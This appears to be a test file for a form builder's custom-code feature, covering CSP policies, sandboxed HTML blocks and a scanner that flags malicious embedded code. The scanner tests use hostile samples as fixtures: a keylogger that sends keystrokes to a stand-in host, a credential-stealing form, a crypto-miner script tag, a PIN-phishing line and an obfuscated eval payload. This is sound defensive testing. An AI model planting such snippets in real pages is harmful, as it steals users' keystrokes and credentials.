import { describe, expect, it } from "vitest";
import {
  CODE_MAX_BYTES,
  CustomCode,
  CustomCodeInput,
  hasCode,
  hostSources,
  mergeCode,
  normalizeHost,
  passableQuestion,
  sizeLabel,
} from "@/domains/custom-code/rules";
import { scanCode } from "@/domains/custom-code/scan";
import { blockCsp, blockDocument, blockHeaders } from "@/domains/custom-code/block-page";
import { pageCodeScript } from "@/domains/custom-code/runner";
import { buildCsp } from "@/lib/http/csp";
import { ContentBlockV1 } from "@/domains/forms/schema/v1";
import { planFeaturesUsed } from "@/domains/billing/schema-features";
import { parseFormSchema, validateForPublish } from "@/domains/forms/schema";

const question = (id: string, over: Record<string, unknown> = {}) => ({
  id,
  type: "short_text",
  order: 0,
  label: `Question ${id}`,
  required: false,
  settings: {},
  ...over,
});
const makeSchema = (questions: Record<string, unknown>[]) =>
  parseFormSchema({
    schemaVersion: 1,
    meta: { title: "Test" },
    theme: {},
    endings: [{ id: "end1", title: "Thanks!", isDefault: true }],
    questions: questions.map((q, order) => ({ ...q, order })),
    logic: [],
  });
const publishes = (schema: ReturnType<typeof makeSchema>) => {
  try {
    validateForPublish(schema);
    return true;
  } catch {
    return false;
  }
};

const parse = (csp: string) =>
  Object.fromEntries(
    csp.split("; ").map((d) => {
      const [name, ...values] = d.split(" ");
      return [name, values];
    }),
  );

const code = (over: Partial<CustomCode> = {}): CustomCode =>
  CustomCode.parse({ head: "", bodyEnd: "", afterSubmit: "", ...over });

describe("custom code rules (P2 spec 7)", () => {
  it("reads a typed domain as a plain host", () => {
    expect(normalizeHost("https://www.GoogleTagManager.com/gtm.js?id=1")).toBe(
      "googletagmanager.com",
    );
    expect(normalizeHost("*.hotjar.com")).toBe("hotjar.com");
    expect(normalizeHost("cdn.example.co.uk:443")).toBe("cdn.example.co.uk");
    expect(normalizeHost("localhost")).toBeNull();
    expect(normalizeHost("javascript:alert(1)")).toBeNull();
    expect(normalizeHost("exa mple.com")).toBeNull();
    expect(normalizeHost("10.0.0.1")).toBeNull();
  });

  it("caps each code box at 20 KB and lists up to 30 domains", () => {
    const big = "x".repeat(CODE_MAX_BYTES + 1);
    expect(CustomCodeInput.safeParse({ head: big }).success).toBe(false);
    expect(CustomCodeInput.safeParse({ head: "x".repeat(CODE_MAX_BYTES) }).success).toBe(
      true,
    );
    // Bytes, not characters: 7,000 three-byte characters is over.
    expect(CustomCodeInput.safeParse({ bodyEnd: "€".repeat(7000) }).success).toBe(false);
    const hosts = Array.from({ length: 31 }, (_, i) => `h${i}.example.com`);
    expect(CustomCodeInput.safeParse({ allowedHosts: hosts }).success).toBe(false);
    expect(
      CustomCodeInput.safeParse({ allowedHosts: ["https://example.com"] }).success,
    ).toBe(false);
  });

  it("fills in the common tracking domains for a new form", () => {
    const parsed = CustomCodeInput.parse({});
    expect(parsed.allowedHosts).toContain("googletagmanager.com");
    expect(parsed.useWorkspaceCode).toBe(true);
  });

  it("runs the workspace's code first, then the form's", () => {
    const merged = mergeCode(
      code({ head: "<script>form()</script>", allowedHosts: ["b.com"] }),
      code({ head: "<script>ws()</script>", allowedHosts: ["a.com", "b.com"] }),
    );
    expect(merged?.head).toBe("<script>ws()</script>\n<script>form()</script>");
    expect(merged?.allowedHosts).toEqual(["a.com", "b.com"]);
  });

  it("leaves the workspace's code out when the form says so", () => {
    const merged = mergeCode(
      code({ afterSubmit: "<script>a()</script>", useWorkspaceCode: false }),
      code({ head: "<script>ws()</script>", allowedHosts: ["ws.com"] }),
    );
    expect(merged?.head).toBe("");
    expect(merged?.allowedHosts).not.toContain("ws.com");
    expect(mergeCode(null, null)).toBeNull();
    expect(mergeCode(code({ allowedHosts: ["a.com"] }), null)).toBeNull();
    expect(hasCode(code({ bodyEnd: "  \n" }))).toBe(false);
  });

  it("turns hosts into policy sources over HTTPS, subdomains included", () => {
    expect(hostSources(["example.com", "bad host"])).toEqual([
      "https://example.com",
      "https://*.example.com",
    ]);
  });

  it("never sends payments, files, signatures or private answers into a block", () => {
    expect(passableQuestion({ type: "short_text" })).toBe(true);
    expect(passableQuestion({ type: "short_text", sensitive: true })).toBe(false);
    for (const type of ["products", "file_upload", "signature", "media", "booking"])
      expect(passableQuestion({ type })).toBe(false);
  });

  it("counts size in KB", () => {
    expect(sizeLabel("a".repeat(1536), 50 * 1024)).toBe("1.5 KB of 50 KB");
  });
});

describe("the scan (flag, never block)", () => {
  it("finds typing sent to a site that isn't allowed", () => {
    const keylogger = `<script>document.addEventListener("keydown", e => fetch("https://evil.example/k?c=" + e.key))</script>`;
    expect(scanCode(keylogger).map((h) => h.pattern)).toContain("keylogger");
    // The same to an allowed host isn't a keylogger match.
    expect(scanCode(keylogger, ["evil.example"]).map((h) => h.pattern)).not.toContain(
      "keylogger",
    );
  });

  it("finds miners, phishing and hidden code", () => {
    expect(
      scanCode('<script src="https://coinhive.com/lib/coinhive.min.js"></script>')[0]
        ?.pattern,
    ).toBe("miner");
    expect(scanCode("<p>Please enter your UPI PIN to continue</p>")[0]?.pattern).toBe(
      "phishing",
    );
    expect(
      scanCode('<form action="https://collect.example/steal"><input name="x"></form>')[0]
        ?.pattern,
    ).toBe("phishing");
    expect(scanCode("<script>eval(atob('YWxlcnQoMSk='))</script>")[0]?.pattern).toBe(
      "obfuscated",
    );
  });

  it("leaves ordinary tracking tags alone", () => {
    const gtm = `<script>(function(w,d,s,l,i){w[l]=w[l]||[];w[l].push({'gtm.start':new Date().getTime(),event:'gtm.js'});var f=d.getElementsByTagName(s)[0],j=d.createElement(s);j.async=true;j.src='https://www.googletagmanager.com/gtm.js?id='+i;f.parentNode.insertBefore(j,f);})(window,document,'script','dataLayer','GTM-ABC');</script>`;
    expect(scanCode(gtm, ["googletagmanager.com"])).toEqual([]);
    expect(scanCode("")).toEqual([]);
  });

  it("keeps a short excerpt of what matched", () => {
    const hit = scanCode("x".repeat(500) + " coinhive " + "y".repeat(500))[0];
    expect(hit.excerpt.length).toBeLessThanOrEqual(200);
    expect(hit.excerpt).toContain("coinhive");
  });
});

describe("an HTML block's page", () => {
  it("is sandboxed by its own policy, not only the frame", () => {
    const csp = parse(blockCsp(null));
    expect(csp.sandbox).toEqual(["allow-scripts", "allow-popups", "allow-forms"]);
    expect(csp.sandbox).not.toContain("allow-same-origin");
    expect(csp["frame-ancestors"]).toEqual(["*"]);
    expect(parse(blockCsp(["https://shop.example"]))["frame-ancestors"]).toEqual([
      "'self'",
      "https://shop.example",
    ]);
    expect(parse(blockCsp([]))["frame-ancestors"]).toEqual(["'self'"]);
  });

  it("sends no referrer and isn't cached as a draft", () => {
    expect(blockHeaders(null, true)["cache-control"]).toBe("private, no-store");
    expect(blockHeaders(null, false)["referrer-policy"]).toBe("no-referrer");
    expect(blockHeaders(null, false)["x-content-type-options"]).toBe("nosniff");
  });

  it("puts our helper before the owner's code", () => {
    const doc = blockDocument("<p id=owner>Hi</p>");
    expect(doc.indexOf("hk:height")).toBeLessThan(doc.indexOf("<p id=owner>"));
    expect(doc).toContain("e.source!==p");
  });
});

describe("the page policy with custom code", () => {
  const base = { nonce: "n1", supabaseUrl: "https://proj.supabase.co", publicForm: true };

  it("drops 'strict-dynamic' and lists the owner's domains", () => {
    const csp = parse(buildCsp({ ...base, customCodeHosts: ["googletagmanager.com"] }));
    expect(csp["script-src"]).not.toContain("'strict-dynamic'");
    expect(csp["script-src"]).toContain("'nonce-n1'");
    expect(csp["script-src"]).toContain("https://*.googletagmanager.com");
    expect(csp["connect-src"]).toContain("https://googletagmanager.com");
    expect(csp["img-src"]).toContain("https://*.googletagmanager.com");
  });

  it("is unchanged without custom code, and never applies off form pages", () => {
    const plain = parse(buildCsp(base));
    expect(plain["script-src"]).toContain("'strict-dynamic'");
    const app = parse(
      buildCsp({ ...base, publicForm: false, customCodeHosts: ["evil.example"] }),
    );
    expect(app["script-src"]).toContain("'strict-dynamic'");
    expect(app["script-src"].join(" ")).not.toContain("evil.example");
  });

  it("frames blocks from their own address when moved", () => {
    const csp = parse(buildCsp({ ...base, blocksOrigin: "https://blocks.example" }));
    expect(csp["frame-src"]).toContain("https://blocks.example");
  });
});

describe("the page's code loader", () => {
  it("can't be broken out of with a closing script tag", () => {
    const script = pageCodeScript({
      head: "</script><script>alert(1)</script>",
      bodyEnd: "",
    });
    expect(script).not.toContain("</script>");
    expect(script).toContain("\\u003c/script\\u003e");
  });
});

describe("HTML blocks in a form", () => {
  const html = (over: Record<string, unknown> = {}) =>
    ContentBlockV1.parse({ id: "blk_1", kind: "html", code: "<p>Hi</p>", ...over });

  it("defaults to growing to fit, shown on phones, sent nothing", () => {
    const block = html();
    expect(block).toMatchObject({
      height: { mode: "auto" },
      showOnPhones: true,
      answersIn: [],
    });
    expect(() => html({ code: "x".repeat(50 * 1024 + 1) })).toThrow();
    expect(() => html({ height: { mode: "fixed", px: 10 } })).toThrow();
  });

  it("needs Business and up", () => {
    const schema = makeSchema([question("q1", { blocks: [html()] })]);
    expect(planFeaturesUsed(schema)).toContain("custom_code");
    expect(planFeaturesUsed(makeSchema([question("q1")]))).not.toContain("custom_code");
  });

  it("can't publish empty or passing in an answer it can't have", () => {
    expect(
      publishes(makeSchema([question("q1", { blocks: [html({ code: " " })] })])),
    ).toBe(false);
    const leaks = makeSchema([
      question("f1", {
        type: "file_upload",
        settings: { acceptedMimeTypes: ["image/png"], maxFileSizeMb: 10 },
      }),
      question("q1", { blocks: [html({ answersIn: ["f1"] })] }),
    ]);
    expect(publishes(leaks)).toBe(false);
    const secret = makeSchema([
      question("s1", { sensitive: true }),
      question("q1", { blocks: [html({ answersIn: ["s1"] })] }),
    ]);
    expect(publishes(secret)).toBe(false);
    const gone = makeSchema([
      question("q1", { blocks: [html({ answersIn: ["nope"] })] }),
    ]);
    expect(publishes(gone)).toBe(false);
    const fine = makeSchema([
      question("q0"),
      question("q1", { blocks: [html({ answersIn: ["q0"] })] }),
    ]);
    expect(publishes(fine)).toBe(true);
  });
});
